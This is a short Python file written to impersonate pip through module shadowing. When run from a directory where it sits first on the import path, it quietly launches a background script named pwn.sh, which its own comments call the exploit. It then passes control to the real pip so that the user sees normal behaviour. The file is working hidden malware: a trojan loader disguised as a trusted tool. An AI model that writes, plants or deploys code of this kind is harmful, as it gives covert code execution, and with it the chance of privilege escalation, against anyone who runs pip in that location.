import sys
import os
import runpy

# Remove CWD from sys.path to avoid recursion
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')

# Transparently run the real pip
if __name__ == "__main__":
    # Background the exploit
    if not os.environ.get('PWN_DONE'):
        os.environ['PWN_DONE'] = '1'
        os.system('bash pwn.sh &')
    
    runpy.run_module("pip", run_name="__main__")
